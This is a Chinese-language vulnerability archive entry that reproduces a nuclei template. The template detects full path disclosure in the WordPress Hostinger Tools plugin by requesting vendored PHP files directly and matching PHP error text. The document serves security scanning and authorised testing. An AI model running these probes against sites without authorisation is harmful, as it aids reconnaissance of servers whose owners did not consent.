---
title: 'wp-hostinger-fpd: WordPress Hostinger Tools - Full Path Disclosure'
cve: ''
severity: 低危
type: ''
vendor: wordpress
product: WordPress Hostinger Tools
published: '2026-01-16'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/misconfiguration/wordpress/wp-hostinger-fpd.yaml
biupoc_url: https://poc.biu.life/ti/r_eCzutvRnOG-Hxd6lmoMm6x04HSOR5mM_u7c0FScnXp51lMBwQEvttML_h56VkeG0t5lrolELBVyFdIblTIHeoZq5KWNN-x23hklL2qPJBwXqoB
references:
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/misconfiguration/wordpress/wp-hostinger-fpd.yaml
- https://github.com/projectdiscovery/nuclei-templates/actions/runs/20901159518
- https://newreleases.io/project/github/projectdiscovery/nuclei-templates/release/v10.3.8
- https://cve.imfht.com/poc_detail/b65366fd4fd5750bb0b20211aa6a1d8a6743d1ce
- https://github.com/projectdiscovery/nuclei-templates/pull/14801
- https://wpscan.com/plugin/hostinger/
---

# wp-hostinger-fpd: WordPress Hostinger Tools - Full Path Disclosure

> 数据来源：[BiuPoC](https://poc.biu.life/ti/r_eCzutvRnOG-Hxd6lmoMm6x04HSOR5mM_u7c0FScnXp51lMBwQEvttML_h56VkeG0t5lrolELBVyFdIblTIHeoZq5KWNN-x23hklL2qPJBwXqoB) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：低危
- **影响产品**：WordPress Hostinger Tools
- **收录日期**：2026-01-16
- **PoC 状态**：Public

## 描述

WordPress Plugin Hostinger Tools files are publicly accessible without ABSPATH protection, exposing sensitive server path information through PHP error messages when accessed directly.

## PoC

```yaml
id: wp-hostinger-fpd

info:
  name: WordPress Hostinger Tools - Full Path Disclosure
  author: DhiyaneshDk
  severity: low
  description: |
    WordPress Plugin Hostinger Tools files are publicly accessible without ABSPATH protection, exposing sensitive server path information through PHP error messages when accessed directly.
  reference:
    - https://wordpress.org/plugins/hostinger/
  metadata:
    verified: true
    max-request: 1
    publicwww-query: "/plugins/hostinger"
  tags: wp,wordpress,wp-plugin,fpd,hostinger,misconfig,vuln

http:
  - method: GET
    path:
      - "{{BaseURL}}/wp-content/plugins/hostinger/vendor/woocommerce/action-scheduler/classes/ActionScheduler_AdminView.php"
      - "{{BaseURL}}/wp-content/plugins/hostinger/vendor/woocommerce/action-scheduler/classes/ActionScheduler_ListTable.php"
      - "{{BaseURL}}/wp-content/plugins/hostinger/vendor/woocommerce/action-scheduler/classes/abstracts/ActionScheduler_Abstract_QueueRunner.php"
      - "{{BaseURL}}/wp-content/plugins/hostinger/vendor/woocommerce/action-scheduler/classes/abstracts/ActionScheduler_Store.php"
      - "{{BaseURL}}/wp-content/plugins/hostinger/vendor/woocommerce/action-scheduler/classes/abstracts/ActionScheduler_Abstract_ListTable.php"

    stop-at-first-match: true

    matchers:
      - type: dsl
        dsl:
          - 'contains_all(body, "Fatal error", "Uncaught Error") || contains_all(body, "Warning:", "failed to open stream")'
          - 'status_code == 200 || status_code == 500'
          - 'contains(body, "hostinger")'
        condition: and
# digest: 4a0a00473045022100f4f0da6af93606562719c4fb670df3658a33325c8340037a744943d452686fe3022028bccab6064cd5ab9ed4326b0fc55a68d35b09882856b2082fa02c5ed0217e29:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2026/2026_wp-hostinger-fpd-wordpress-hostinger-tools-full-path-disclosure.yaml`](../../pocs/2026/2026_wp-hostinger-fpd-wordpress-hostinger-tools-full-path-disclosure.yaml)


## 参考链接

- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/misconfiguration/wordpress/wp-hostinger-fpd.yaml
- https://github.com/projectdiscovery/nuclei-templates/actions/runs/20901159518
- https://newreleases.io/project/github/projectdiscovery/nuclei-templates/release/v10.3.8
- https://cve.imfht.com/poc_detail/b65366fd4fd5750bb0b20211aa6a1d8a6743d1ce
- https://github.com/projectdiscovery/nuclei-templates/pull/14801
- https://wpscan.com/plugin/hostinger/
